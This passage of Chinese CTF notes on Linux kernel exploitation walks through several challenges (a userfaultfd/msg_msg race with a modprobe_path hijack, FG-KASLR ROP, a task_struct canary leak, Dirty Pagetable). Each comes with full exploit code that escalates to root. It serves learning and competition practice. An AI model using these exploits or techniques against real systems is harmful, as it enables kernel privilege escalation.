  v7 = copy_from_user(v5, v14, 1024LL);
  if ( v7 )
    return 0LL;
  while ( 1 )
  {
    v8 = (int)v7;
    if ( !addrList[v7] )
      break;
    if ( ++v7 == 32 )
      return 0LL;
  }
  ++addFlags;
  result = 0LL;
  addrList[v8] = v6;
  return result;
}
```

### 思路

这题调试了一下应该是没有开启random_list和Hardened freelist的,并且CONFIG_MEMCG_KMEM=n

每个皆只能使用两次

1. 注册两个userfaultfd,分别用于两次条件竞争,开启两个线程与userfaultfd配合
2. 第一次add一个obj0,然后edit触发条件竞争,释放掉obj0又将其申请为msg_msg结构体(除这个外还需要再申请一个相同的),然后userfaultfd默认缺页处理操作填充内容时覆盖msg_msg的header字段
3. 再申请pipe,其pipe_buffer刚好又位于msg_msg的后方,此时读取msg_msg便能够泄露pipe_buffer的内容,也就能够泄露kernel代码段基址,然后又能够通过之前申请的另一个msg_msg的prev字段获得内核堆地址
4. 第二次add一个obj1,再次edit触发条件竞争,又将obj1释放,然后缺页处理函数填充内容时刚好覆盖掉obj的next指针为modprobe_path的地址
5. 然后构造好modprobe_path,这里因为会将obj置零,所以有些关键数据需要手动恢复(特别是kmod相关的)
6. 然后再两次申请msg_msg即可劫持
7. 触发modprobe

**exp:**

```c
#define _GNU_SOURCE
#include <fcntl.h>
#include <pthread.h>
#include <stdio.h>
#include <stdlib.h>
#include <sys/msg.h>
#include <sys/syscall.h>
#include <linux/userfaultfd.h>
#include <poll.h>
#include <sys/mman.h>
#include <sys/ioctl.h>
#include <semaphore.h>

#define CLOSE printf("\033[0m");
#define RED printf("\033[31m");
#define GREEN printf("\033[36m");
#define BLUE printf("\033[34m");
#define real(a) a+kernel_base-0xffffffff81000000
#define PAGE_SIZE 0X1000
#define MSG_COPY        040000

size_t fd;
size_t kernel_base;
size_t tmp_buf[0x500];
char *msg_buf;
size_t fake_ops_buf[0x100];

int ms_qid[0x100];
int pipe_fd[0x20][2];

sem_t sem_addmsg;
sem_t sem_editmsg;
sem_t edit_down;
sem_t edit_heap_next;
sem_t sem_edit_msg_for_modpath;

struct list_head {
    size_t    next;
    size_t    prev;
};

struct msg_msg {
    struct list_head m_list;
    size_t    m_type;
    size_t    m_ts;
    size_t    next;
    size_t    security;
};

struct msg_msgseg {
    size_t    next;
};

// struct msgbuf {
//     long mtype;
//     char mtext[0];
// };

int getMsgQueue(void)
{
    return msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
}

int readMsg(int msqid, void *msgp, size_t msgsz, long msgtyp)
{
    return msgrcv(msqid, msgp, msgsz, msgtyp, 0);
}

/**
 * the msgp should be a pointer to the `struct msgbuf`,
 * and the data should be stored in msgbuf.mtext
 */
int writeMsg(int msqid, void *msgp, size_t msgsz, long msgtyp)
{
    ((struct msgbuf*)msgp)->mtype = msgtyp;
    return msgsnd(msqid, msgp, msgsz, 0);
}

/* for MSG_COPY, `msgtyp` means to read no.msgtyp msg_msg on the queue */
int peekMsg(int msqid, void *msgp, size_t msgsz, long msgtyp)
{
    return msgrcv(msqid, msgp, msgsz, msgtyp,
                  MSG_COPY | IPC_NOWAIT | MSG_NOERROR);
}

void buildMsg(struct msg_msg *msg, size_t m_list_next, size_t m_list_prev,
              size_t m_type, size_t m_ts,  size_t next, size_t security)
{
    msg->m_list.next = m_list_next;
    msg->m_list.prev = m_list_prev;
    msg->m_type = m_type;
    msg->m_ts = m_ts;
    msg->next = next;
    msg->security = security;
}

typedef struct delete
{
    size_t idx;
}delete_arg;

typedef struct edit
{
    size_t idx;
    size_t size;
    char *content;
}edit_arg;

typedef struct add
{
    size_t idx;
    char *content;
}add_arg;

void ErrExit(char* err_msg)
{
    puts(err_msg);
    exit(-1);
}

void add(char *content)
{
    add_arg tmp=
    {
        .content = content,
    };

    ioctl(fd,0x20,&tmp);
}

void delete(size_t idx)
{
    delete_arg tmp=
    {
        .idx=idx,
    };

    ioctl(fd,0x30,&tmp);
}

void edit(size_t idx,size_t size,char *content)
{
    edit_arg tmp=
    {
        .idx=idx,
        .size = size,
        .content=content,
    };

    ioctl(fd,0x50,&tmp);
}

void leak(size_t *content,size_t size)
{
    printf("[*]Leak: ");
    for(int i=0;i<(int)(size/8);i++)
    {
       printf("%llx\n",content[i]);
    }
}

void RegisterUserfault(void *fault_page, void* handler)
{
    pthread_t thr;
    struct uffdio_api ua;
    struct uffdio_register ur;
    size_t uffd  = syscall(__NR_userfaultfd, O_CLOEXEC | O_NONBLOCK);
    ua.api = UFFD_API;
    ua.features    = 0;
    if (ioctl(uffd, UFFDIO_API, &ua) == -1)
        ErrExit("[-] ioctl-UFFDIO_API");

    ur.range.start = (unsigned long)fault_page; //我们要监视的区域
    ur.range.len   = PAGE_SIZE;
    ur.mode        = UFFDIO_REGISTER_MODE_MISSING;
    if (ioctl(uffd, UFFDIO_REGISTER, &ur) == -1) //注册缺页错误处理，当发生缺页时，程序会阻塞，此时，我们在另一个线程里操作
        ErrExit("[-] ioctl-UFFDIO_REGISTER");
    //开一个线程，接收错误的信号，然后处理
    int s = pthread_create(&thr, NULL,handler, (void*)uffd);
    if (s!=0)
        ErrExit("[-] pthread_create");
}

static char *page = NULL; // 你要拷贝进去的数据
static char *buf = NULL;
static char *buf2 = NULL;
static char *buf3 = NULL;
static long page_size;

static void *
fault_handler_thread(void *arg)
{
    struct uffd_msg msg;
    unsigned long uffd = (unsigned long) arg;
    puts("[+] sleep3 handler created");
    int nready;
    struct pollfd pollfd;
    pollfd.fd = uffd;
    pollfd.events = POLLIN;
    nready = poll(&pollfd, 1, -1);
    puts("[+] sleep3 handler unblocked");

    sem_post(&sem_addmsg);

    if (nready != 1)
    {
        ErrExit("[-] Wrong poll return val");
    }
    nready = read(uffd, &msg, sizeof(msg));
    if (nready <= 0)
    {
        ErrExit("[-] msg err");
    }
    sem_wait(&sem_editmsg);

    char* page = (char*) mmap(NULL, PAGE_SIZE, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (page == MAP_FAILED)
    {
        ErrExit("[-] mmap err");
    }
    struct uffdio_copy uc;
    // init page
    memset(page, 0, sizeof(page));
    memset(tmp_buf, 0, 0x50);
    tmp_buf[3] = 0xd00;
    memcpy(page,tmp_buf,0x50);
    // strcpy(page,"Lotus_just_Test");
    uc.src = (unsigned long) page;
    uc.dst = (unsigned long) msg.arg.pagefault.address & ~(PAGE_SIZE - 1);
    uc.len = PAGE_SIZE;
    uc.mode = 0;
    uc.copy = 0;
    ioctl(uffd, UFFDIO_COPY, &uc);
    puts("[+] sleep3 handler done");
    return NULL;
}

void UAF()
{
    sem_wait(&sem_addmsg);
    delete(0);
    // RED puts("in"); CLOSE
    int ret=0;
    for (int i = 0; i < 0x1; i++)
    {
        ms_qid[i] = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
        if (ms_qid[i] < 0)
        {
            puts("[x] msgget!");
            return -1;
        }
    }

    for (int i = 0; i < 0x2; i++)
    {
        memset(msg_buf, 'A' + i, 0X400 - 8);
        ret = msgsnd(ms_qid[0], msg_buf, 0x400 - 0x30, 0);
        if (ret < 0)
        {
            puts("[x] msgsnd!");
            return -1;
        }
    }
    RED puts("[*] msg_msg spraying finish."); CLOSE
    sem_post(&sem_editmsg);

}

static void *
fault_handler_thread2(void *arg)
{
    struct uffd_msg msg;
    unsigned long uffd = (unsigned long) arg;
    puts("[+] edit heap->next handler created");
    int nready;
    struct pollfd pollfd;
    pollfd.fd = uffd;
    pollfd.events = POLLIN;
    nready = poll(&pollfd, 1, -1);
    puts("[+] edit heap->next handler unblocked");

    sem_post(&edit_heap_next);

    if (nready != 1)
    {
        ErrExit("[-] Wrong poll return val");
    }
    nready = read(uffd, &msg, sizeof(msg));
    if (nready <= 0)
    {
        ErrExit("[-] msg err");
    }

    sem_wait(&edit_down);

    char* page = (char*) mmap(NULL, PAGE_SIZE, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (page == MAP_FAILED)
    {
        ErrExit("[-] mmap err");
    }
    struct uffdio_copy uc;
    // init page
    memset(page, 0, sizeof(page));
    memcpy(page,fake_ops_buf,0x208);
    // leak(page,0x208);
    // strcpy(page,"Lotus_just_Test");
    uc.src = (unsigned long) page;
    uc.dst = (unsigned long) msg.arg.pagefault.address & ~(PAGE_SIZE - 1);
    uc.len = PAGE_SIZE;
    uc.mode = 0;
    uc.copy = 0;
    ioctl(uffd, UFFDIO_COPY, &uc);

    puts("[+] edit heap->next handler down!");
    return NULL;
}

void UAF2()
{
    sem_wait(&edit_heap_next);
    delete(0);
    sem_post(&edit_down);
}

void modprobe_path_hijack(void){
    puts("[*] Returned to userland, setting up for fake modprobe");
    system("echo '#!/bin/sh\nchmod 777 /flag\n' > /tmp/Lotus.sh");

    system("chmod +x /tmp/Lotus.sh");
    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/fake");
    system("chmod +x /tmp/fake");
    // system("cat /proc/sys/kernel/modprobe");
    puts("[*] Run unknown file");
    system("/tmp/fake");
    system("ls -al /flag");
    system("cat /flag");

    RED puts("[*]Get shell!"); CLOSE
    sleep(5);
}

int main()
{

    pthread_t edit_t,edit2_t;

    msg_buf = malloc(0x1000);
    memset(msg_buf, 0, 0x1000);

    fd = open("/dev/kernelpwn",O_RDWR);
    buf = (char*) mmap(NULL, 0x1000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0); //for edit msg->m_ts

    buf2 = (char*) mmap(NULL, 0x1000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);//for spray the msg_msg and edit msg->next

    RegisterUserfault(buf,fault_handler_thread);
    RegisterUserfault(buf2,fault_handler_thread2);

    sem_init(&sem_addmsg,0,0);
    sem_init(&sem_editmsg,0,0);
    sem_init(&edit_heap_next,0,0);
    sem_init(&sem_edit_msg_for_modpath,0,0);
    sem_init(&edit_down,0,0);

    add("TEST_chunk");
    pthread_create(&edit_t,NULL,UAF,0);
    pthread_create(&edit2_t,NULL,UAF2,0);

    edit(0,0x20,buf);
    GREEN puts("[*]Write in!"); CLOSE

    for (int i = 0; i < 1; i++)
    {
        if (pipe(pipe_fd[i]) < 0)
        {
            RED puts("failed to create pipe!"); CLOSE
        }

        if (write(pipe_fd[i][1], "_Lotus_", 8) < 0)
        {
            RED puts("failed to write the pipe!"); CLOSE
        }
    }

    RED puts("[*] pipe_buffer spraying finish."); CLOSE

    memset(tmp_buf, 0, 0x1000);
    if(peekMsg(ms_qid[0],tmp_buf,0xe00,0)<0)
    {
        RED puts("[*]Leak error!"); CLOSE
    }
    // leak(tmp_buf,0xd00);
    kernel_base = tmp_buf[0x7e8/8]-0x103ed80;
    size_t pipe_addr =  tmp_buf[0x3e0/8]+0xc00;
    BLUE printf("[*]Kernel_base: 0x%llx\n",kernel_base); CLOSE
    BLUE printf("[*]pipe_addr: 0x%llx\n",pipe_addr); CLOSE

    close(pipe_fd[0][0]);
    close(pipe_fd[0][1]);
    // size_t push_rsi_pop_rsp = real(0xffffffff81934056);//push rsi; pop rsp; retf;
    // size_t push_rsi_pop_rbp = real(0xffffffff81422d1f);//push rsi; pop rbp; ret;
    // size_t call_rsi_leave_ret = real(0xffffffff81c0114d);//call rsi; nop; nop; nop; leave; ret;
    size_t modprobe_path = real(0xffffffff82a6c000);
    memset(fake_ops_buf, 0x61,0x800);

    fake_ops_buf[0x200/8] = modprobe_path-0xc0;

    add("Lotus_chunk");

    edit(0,0x208,buf2);

    for (int i = 1; i < 0x3; i++)
    {
        ms_qid[i] = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
        if (ms_qid[i] < 0)
        {
            puts("[x] msgget!");
            return -1;
        }
    }

    size_t modprobe_path_buf[0x80];
    memset(modprobe_path_buf,0,0x400);
    int idx=0x34;
    modprobe_path_buf[idx++]=real(0xffffffff82a6c108);
    modprobe_path_buf[idx++]=real(0xffffffff82a6c108);
    modprobe_path_buf[idx++]=0x32;

    modprobe_path_buf[0]=0xdeadbeef;

    modprobe_path_buf[0x13]=0x746f4c2f706d742f;
    modprobe_path_buf[0x14]=0x68732e7375;

    for (int i = 1; i < 0x3; i++)
    {

        int ret = msgsnd(ms_qid[i], modprobe_path_buf, 0x400 - 0x30, 0);
        if (ret < 0)
        {
            puts("[x] msgsnd!");
            return -1;
        }
    }
    RED puts("[*]edit modprobe_path success."); CLOSE
    modprobe_path_hijack();

}
```

## hxpctf2020-kernel rop

这题本身没什么东西,就是直接贴脸的栈溢出

不过比较不同的是开启了fgkaslr保护,这个还是第一次遇到,于是单独记录一下

题目常规保护smap,smep,kaslr,kpti基本都开了

模块也没什么好分析的

注册了read和wrtie,然后就是十分明显的栈溢出

要按照往常的思路,直接泄露canary和text段,然后直接rop提权就行了,

但是因为fgkaslr的存在,我们的利用多了不少限制

### 流程

首先就是泄露canary,然后我们需要在栈上找一个位于`.text`区的地址

![](./images/02.webp)

使用该地址得到内核的基址

然后**就可以使用`.text`节区的gadget**了,此时可以去修改`modprobe_path`,亦或者进一步得到`commit_creds`和`prerpare_kernel_cred`

要得到被随机化的函数指针,首先因为已经泄露了内核基址,所以完全可以得到`__ksymtab_func_name`

然后再利用如下这样的gadget,并辅以一些内联汇编,完全可以得到函数随机化后的地址

```
0xffffffff81004d11: pop rax; ret; [0x4d11]
0xffffffff81015a7f: mov rax, qword ptr [rax]; pop rbp; ret; [0x15a7f]
```

如果选择修改`modprobe_path`的话,就需要找到一些可以`mov [reg],reg`这样的寄存器修改`modprobe_path`内存变量

之后就是常规做法了

**exp:**

```c
#include <fcntl.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>

void leak_stack(int, unsigned long *);
void save_state(void);
void fetch_commit(void);
void leak_prep(void);
void fetch_prep(void);
void make_cred(void);
void fetch_cred(void);
void send_cred(void);
void getshell(void);

int fetch;
int fd;

unsigned long user_cs, user_ss, user_sp, user_rflags;
unsigned long commit_creds, prepare_kcred, ksymtab_commit_creds, ksymtab_prepare_kcred;
unsigned long canary, image_base;
unsigned long cred_struct_ptr;

//arbitrary read gadgets
unsigned long pop_rax; //pop rax ; ret
unsigned long mov_eax_pop; //mov eax, dword ptr [rax] ; pop rbp ; ret

//other gadgets
unsigned long kpti_trampoline; //followed by 2 pops
unsigned long pop_rdi;

int main(void)
{
	save_state();

	fd = open("/dev/hackme", O_RDWR);

	printf("[+]Leaking Stack...\n");
	int size = 50;
	unsigned long buf[size];
	leak_stack(size, buf);

	canary = buf[16];
	image_base = buf[38]-0xa157;

	printf("[+]Canary: %lx\n", canary);
	printf("[+]Image Base: %lx\n", image_base);

	pop_rax = image_base + 0x4d11;
	mov_eax_pop = image_base + 0x15a80;
	kpti_trampoline = image_base + 0x200f26;

	ksymtab_commit_creds = image_base + 0xf87d90;
	ksymtab_prepare_kcred = image_base + 0xf8d4fc;

	//leak commit_creds
	int offset = 16;
	unsigned long payload[50];
	payload[offset++] = canary;
	payload[offset++] = 0;
	payload[offset++] = 0;
	payload[offset++] = 0;
	payload[offset++] = pop_rax;
	payload[offset++] = ksymtab_commit_creds;
	payload[offset++] = mov_eax_pop;
	payload[offset++] = 0;
	payload[offset++] = kpti_trampoline;
	payload[offset++] = 0;
	payload[offset++] = 0;
	payload[offset++] = (unsigned long)fetch_commit;
	payload[offset++] = user_cs;
	payload[offset++] = user_rflags;
	payload[offset++] = user_sp;
	payload[offset++] = user_ss;
	write(fd, payload, sizeof(payload));

	return 0;
}

void leak_stack(int size, unsigned long * buf)
{
	read(fd, buf, size*8);
	for (int i = 0; i < size; i++)
		printf("[%d]: %lx\n", i, buf[i]);
}

void save_state(void)
{
	__asm__
	(
	 	".intel_syntax noprefix;"

		"mov user_cs, cs;"
		"mov user_ss, ss;"
		"mov user_sp, rsp;"
		"pushf;"
		"pop user_rflags;"

		".att_syntax;"
	);
	printf("[+]State Saved!\n");
}

void fetch_commit(void)
{
	__asm__
	(
 		".intel_syntax noprefix;"

		"mov fetch, eax;"

		".att_syntax;"
	);
	commit_creds = ksymtab_commit_creds + fetch;
	printf("[+]commit_creds() Leaked: %lx\n", commit_creds);

	leak_prep();
}

void leak_prep(void)
{
	unsigned long payload[50];
	int offset = 16;

	payload[offset++] = canary;
	payload[offset++] = 0;
	payload[offset++] = 0;
	payload[offset++] = 0;
	payload[offset++] = pop_rax;
	payload[offset++] = ksymtab_prepare_kcred;
	payload[offset++] = mov_eax_pop;
	payload[offset++] = 0;
	payload[offset++] = kpti_trampoline;
	payload[offset++] = 0;
	payload[offset++] = 0;
	payload[offset++] = (unsigned long)fetch_prep;
	payload[offset++] = user_cs;
	payload[offset++] = user_rflags;
	payload[offset++] = user_sp;
	payload[offset++] = user_ss;

	write(fd, payload, sizeof(payload));
}

void fetch_prep(void)
{
	__asm__
	(
		".intel_syntax noprefix;"

		"mov fetch, eax;"

		".att_syntax;"
	);
	prepare_kcred = ksymtab_prepare_kcred + fetch;
	printf("[+]prepare_kernel_cred() Leaked: %lx\n", prepare_kcred);

	make_cred();
}

void make_cred(void)
{
	unsigned long payload[50];
	int offset = 16;
	pop_rdi = image_base + 0x6370;

	payload[offset++] = canary;
	payload[offset++] = 0;
	payload[offset++] = 0;
	payload[offset++] = 0;
	payload[offset++] = pop_rdi;
	payload[offset++] = 0;
	payload[offset++] = prepare_kcred;
	payload[offset++] = kpti_trampoline;
	payload[offset++] = 0;
	payload[offset++] = 0;
	payload[offset++] = (unsigned long)fetch_cred;
	payload[offset++] = user_cs;
	payload[offset++] = user_rflags;
	payload[offset++] = user_sp;
	payload[offset++] = user_ss;

	write(fd, payload, sizeof(payload));
}

void fetch_cred(void)
{
	__asm__
	(
	 	".intel_syntax noprefix;"

		"mov cred_struct_ptr, rax;"

		".att_syntax;"
	);
	printf("[+]ptr to cred struct retrieved: %lx\n", cred_struct_ptr);

	send_cred();
}

void send_cred(void)
{

	unsigned long payload[50];
	int offset = 16;

	payload[offset++] = canary;
	payload[offset++] = 0;
	payload[offset++] = 0;
	payload[offset++] = 0;
	payload[offset++] = pop_rdi;
	payload[offset++] = cred_struct_ptr;
	payload[offset++] = commit_creds;
	payload[offset++] = kpti_trampoline;
	payload[offset++] = 0;
	payload[offset++] = 0;
	payload[offset++] = (unsigned long)getshell;
	payload[offset++] = user_cs;
	payload[offset++] = user_rflags;
	payload[offset++] = user_sp;
	payload[offset++] = user_ss;

	write(fd, payload, sizeof(payload));
}

void getshell(void)
{
	if (getuid() == 0)
	{
		printf("[+]Exploit Success!\n");
		system("/bin/sh");
	}
	else
		printf("[-]Exploit Unsuccessful.\n");
	exit(0);
}
```

## ImaginaryCTF2023-opportunity

照样保护全开

然后模块中注册的函数中看起来有问题的只有ioctl和write

```c
__int64 __fastcall device_ioctl(__int64 a1, __int64 a2)
{
  __int64 v2; // rbp
  __int64 v3; // rdx
  __int64 v4; // rbx
  _QWORD v6[36]; // [rsp-120h] [rbp-120h] BYREF

  _fentry__(a1, a2);
  v6[35] = v2;
  v6[33] = __readgsqword(0x28u);
  if ( (_DWORD)a2 != 0x1337 )
    return -1LL;
  v4 = v3;
  copy_from_user(v6);
  return (int)copy_to_user(v4 + 8, v6[0], 256LL);
}

__int64 __fastcall device_write(__int64 a1, __int64 a2)
{
  __int64 v2; // rbp
  _QWORD v4[10]; // [rsp-50h] [rbp-50h] BYREF

  _fentry__(a1, a2);
  v4[9] = v2;
  v4[8] = __readgsqword(0x28u);
  copy_from_user(v4);
  return 0LL;
}
```

ida识别有点问题

总之ioctl存在一个任意读,然后write存在栈溢出

### 思路

有以上这两个漏洞点了,思路就明确了

那么首先肯定要通过任意读读来泄露地址和canary

但是怎么搞呢,直接读取出来的肯定不会包含有我们需要的信息

不过我们可以利用一个特性,在不考虑`harden_usercopy`的情况下,copy_to_user的返回值是未成功copy的数量,我们可以以此来判断是否命中

以上是暴力搜索,不过我们还可以通过cpu_entry_area mapping来获得基址

那么如何泄露canary,栈上的显然没法泄露出来,不过

> 该题开启了内核栈canary保护，因此需要泄漏 在用户空间中，进程canary保存在tls结构体中，由fs寄存器指向，通过fs+0x28访问canary，并且低8位全都为0 而在内核空间中，进程canary保存在进程的task_struct中，且低8位同样也全都为0 而通过任意地址读取，可以通过遍历struct task_struct来泄漏自身进程的canary

内核态下canary位于task_struct中,那如何获得task_struct,一种自然还是暴力搜索

另一种嘛,在泄露了`.text`的前提下,如果导出了`init_task`符号,所有的task_struct是通过双向链表连接的,只要通过这个链表就能得到当前进程的task_struct

> 对于init_task对应的pid 0进程而言，pid和t_pid均为0，stack_canary为低八位为0其他位不为0的8字节数，comm通常为”swapper/0″

但现在还有一个问题,不同版本task_struct之间存在差异,若是有符号表自然能够直接显示出来,但大多数时候题目只给我们一个bzimage,这时候就需要通过特殊标志来定位目标数据了,这样不一定准确,但也没有更好的办法了

> 特别要注意到，struct list_head children中的next指针指向的是下一个task_struct中children成员 + 0x10，而非task_struct头部或list_head的next指针

**exp:**

```c
#include <stdio.h>
#include <fcntl.h>
#include <poll.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <assert.h>
#include <signal.h>
#include <unistd.h>
#include <syscall.h>
#include <pthread.h>
#include <linux/fs.h>
#include <linux/fuse.h>
#include <linux/sched.h>
#include <linux/if_ether.h>
#include <linux/userfaultfd.h>
#include <sys/shm.h>
#include <sys/msg.h>
#include <sys/ipc.h>
#include <sys/prctl.h>
#include <sys/ioctl.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>

struct request
{
	void *ptr;
	char content[0x180];
};

int dev_fd;

uint64_t kernel_base, init_task, prepare_kernel_cred, commit_creds, kpti_trampoline, pop_rdi, cred, canary;

uint64_t user_cs,user_ss,user_eflag,rsp;

void save_state()
{
	asm(
		"movq %%cs, %0;"
		"movq %%ss, %1;"
		"movq %%rsp, %3;"
		"pushfq;"
		"pop %2;"
		: "=r"(user_cs),"=r"(user_ss),"=r"(user_eflag),"=r"(rsp)
		:
		: "memory"
	);
}

int dev_read(void *ptr, void *data)
{
	struct request request_t;

	memset(&request_t, 0, sizeof(struct request));
	request_t.ptr = ptr;

	int ret = ioctl(dev_fd, 0x1337, &request_t);

	memcpy(data, request_t.content, 0x100);

	return ret;
}

int dev_write(void *data, int len)
{
	return write(dev_fd, data, len);
}

void get_shell()
{
	system("/bin/sh");
}

int main()
{
	save_state();
	prctl(PR_SET_NAME, "bkfish");

	dev_fd = open("/dev/window",O_RDWR);

	void *data = malloc(0x200);

	memset(data, 0, 0x200);
	dev_read((void *)(0xfffffe0000000004), data);

	kernel_base = *(uint64_t *)data - 0x1008e00;
	init_task = kernel_base + 0x201b600;
	prepare_kernel_cred = kernel_base + 0xffb80;
	commit_creds = kernel_base + 0xff8a0;
	kpti_trampoline = kernel_base + 0x10010f0 + 22 + 0x20;
	pop_rdi = kernel_base + 0x1d675;

	printf("[+] kernel_base = 0x%llx\n", kernel_base);
	printf("[+] init_task = 0x%llx\n", init_task);
	printf("[+] prepare_kernel_cred = 0x%llx\n", prepare_kernel_cred);
	printf("[+] commit_creds = 0x%llx\n", commit_creds);
	printf("[+] kpti_trampoline = 0x%llx\n", kpti_trampoline);

	uint64_t task_struct = init_task + 0x9f0;
	char comm[0x10];
	for ( ; ; )
	{
		memset(data, 0, 0x200);
		memset(comm, 0, 0x10);
		dev_read((void *)(task_struct + 0x1a8), data);
		strncpy(comm, data, 0x8);

		if (!strncmp(comm, "bkfish", 0x6))
		{
			dev_read((void *)(task_struct - 0x28), data);
			canary = *(uint64_t *)data;
			break;
		}

		memset(data, 0, 0x200);
		dev_read((void *)(task_struct - 0x10), data);
		task_struct = *(uint64_t *)data;
	}

	printf("[+] canary = 0x%llx\n", canary);

	memset(data, 0, 0x200);
	dev_read((void *)(init_task + 0x9f0 + 0x198), data);
	cred = *(uint64_t *)data;

	printf("[+] cred = 0x%llx\n", cred);

	uint64_t ROP[0x30];

	int cnt = 0x8;
	ROP[cnt++] = canary;
	ROP[cnt++] = 0;
	ROP[cnt++] = pop_rdi;
	ROP[cnt++] = cred;
	ROP[cnt++] = commit_creds;
	ROP[cnt++] = kpti_trampoline;
	ROP[cnt++] = 0;
	ROP[cnt++] = 0;
	ROP[cnt++] = (uint64_t)get_shell;
	ROP[cnt++] = user_cs;
	ROP[cnt++] = user_eflag;
	ROP[cnt++] = rsp;
	ROP[cnt++] = user_ss;

	dev_write(ROP, 0x200);
}
```

## l3hctf-kpid

惯例,常规保护还是拉满的

注册了ioctl函数

```c
__int64 __fastcall kpid_act_ioctl(__int64 a1, int a2, __int64 a3)
{
  __int64 v3; // rbx
  __int64 v5[18]; // [rsp+0h] [rbp-90h] BYREF

  v5[16] = __readgsqword(0x28u);
  if ( a2 == 430083 )
  {
    if ( dest_cnt )
    {
      --dest_cnt;
      put_pid(pid);
      return 0LL;
    }
    return -22LL;
  }
  if ( a2 != 360450 )
  {
    if ( a2 == 290817 )
    {
      v3 = -22LL;
      if ( fork_cnt )
      {
        v5[4] = 17LL;
        memset(&v5[5], 0, 88);
        memset(v5, 0, 32);
        nr = kernel_clone(v5);
        pid = find_vpid((unsigned int)nr);
        if ( pid )
        {
          --fork_cnt;
          return 0LL;
        }
      }
      return v3;
    }
    printk(&unk_276);
    return -22LL;
  }
  v3 = -22LL;
  if ( show_cnt )
  {
    if ( copy_to_user(a3, &nr, 4LL) )
    {
      printk(&unk_259);
    }
    else
    {
      --show_cnt;
      return 0LL;
    }
  }
  return v3;
}
```

提供了三个各只能使用一次的功能

kernel_clone就相当于是一个fork函数

漏洞出在**0x69003**功能中

```c
if ( dest_cnt )
{
  --dest_cnt;
  put_pid(pid);
  return 0LL;
}
return 0xFFFFFFFFFFFFFFEALL;
```

释放了pid但是没有释放该进程

题目给出提示：Dirty Pagetable

Dirty PageTable 是一种针对堆相关漏洞的利用手法，主要就是针对 PTE 进行攻击

在 x86-64 Linux 中，通常使用 4 级页表将虚拟地址转换为物理地址

- Dirty Pagetable 以 PTE（页表条目）为目标，这是物理内存之前的最后一个级别
- 在 Linux 中，当需要新的 PTE 时，PTE 的页面也会使用 Buddy 系统进行分配

victim pid 对象的计数字段与有效的 PTE 重合

```c
struct pid
{
	refcount_t count; /* 指向该数据结构的引用次数 */
	unsigned int level;
	spinlock_t lock;
	/* lists of tasks that use this pid */
	struct hlist_head tasks[PIDTYPE_MAX];
	struct hlist_head inodes;
	/* wait queue for pidfd notifications */
	wait_queue_head_t wait_pidfd;
	struct rcu_head rcu;
	struct upid numbers[];
};
```

- count 字段是 pid 对象的第一个字段（8 字节对齐），尽管 count 字段大小为 4 个字节，但它恰好与 PTE 的较低 4 字节重合，因此我们可以通过计数器来修改 PTE
- 由于进程中的 fd 资源有限，它最多只能添加 32768 进行计数，为了打破这个限制，我们可以利用 fork 在多个进程中执行增量原语，此操作允许我们向受害者 PTE 添加足够大的数字

我们可以通过 mmap 来快速分配大量页表：

```c
void *page_spray[N_PAGESPRAY];
for (int i = 0; i < N_PAGESPRAY; i++) {
    page_spray[i] = mmap((void*)(0xdead0000UL + i*0x10000UL),
                         0x8000, PROT_READ|PROT_WRITE,
                         MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    if (page_spray[i] == MAP_FAILED) fatal("mmap");
}

for (int i = start; i < N_PAGESPRAY; i++)
    for (int j = 0; j < 8; j++)
        *(char*)(page_spray[i] + j*0x1000) = 'A' + j;
```

- Linux 内核是惰性的，当 mmap 创建内存时并不会为其绑定页表，只有在第一次读写时才会通过缺页处理来进行绑定

# 拾遗

## kaslr的随机化范围

在qemu模拟中这个选项是默认打开的

kaslr在kernel text部分随机化范围是9位

其在不开启kaslr的情况下,默认是在`0xffffffff81000000`(虽然官方文档是`0xffffffff80000000`)

在开启kaslr后其随机化的9位,还不是很清楚到底是哪几位,不过在多次调试后大致可以判断

是`810`即`1000 0001 0000`这12位中的前两位中四位后三位

所以kaslr的范围是`FFFF FFFF 8100 0000--FFFF FFFF BFE0 0000`

这是一个可接受的范围,爆破一下也不是不行

至于内核其他部分不确定,也没有去调试,不过大致判断也差不多

## slab分配最小大小

在`include/linux/slab.h`中

```c
/*
 * Kmalloc array related definitions
 */

#ifdef CONFIG_SLAB
/*
 * The largest kmalloc size supported by the SLAB allocators is
 * 32 megabyte (2^25) or the maximum allocatable page order if that is
 * less than 32 MB.
 *
 * WARNING: Its not easy to increase this value since the allocators have
 * to do various tricks to work around compiler limitations in order to
 * ensure proper constant folding.
 */
#define KMALLOC_SHIFT_HIGH	((MAX_ORDER + PAGE_SHIFT - 1) <= 25 ? \
				(MAX_ORDER + PAGE_SHIFT - 1) : 25)
#define KMALLOC_SHIFT_MAX	KMALLOC_SHIFT_HIGH
#ifndef KMALLOC_SHIFT_LOW
#define KMALLOC_SHIFT_LOW	5
#endif
#endif

#ifdef CONFIG_SLUB
/*
 * SLUB directly allocates requests fitting in to an order-1 page
 * (PAGE_SIZE*2).  Larger requests are passed to the page allocator.
 */
#define KMALLOC_SHIFT_HIGH	(PAGE_SHIFT + 1)
#define KMALLOC_SHIFT_MAX	(MAX_ORDER + PAGE_SHIFT - 1)
#ifndef KMALLOC_SHIFT_LOW
#define KMALLOC_SHIFT_LOW	3
#endif
#endif

#ifdef CONFIG_SLOB
/*
 * SLOB passes all requests larger than one page to the page allocator.
 * No kmalloc array is necessary since objects of different sizes can
 * be allocated from the same page.
 */
#define KMALLOC_SHIFT_HIGH	PAGE_SHIFT
#define KMALLOC_SHIFT_MAX	(MAX_ORDER + PAGE_SHIFT - 1)
#ifndef KMALLOC_SHIFT_LOW
#define KMALLOC_SHIFT_LOW	3
#endif
#endif

/* Maximum allocatable size */
#define KMALLOC_MAX_SIZE	(1UL << KMALLOC_SHIFT_MAX)
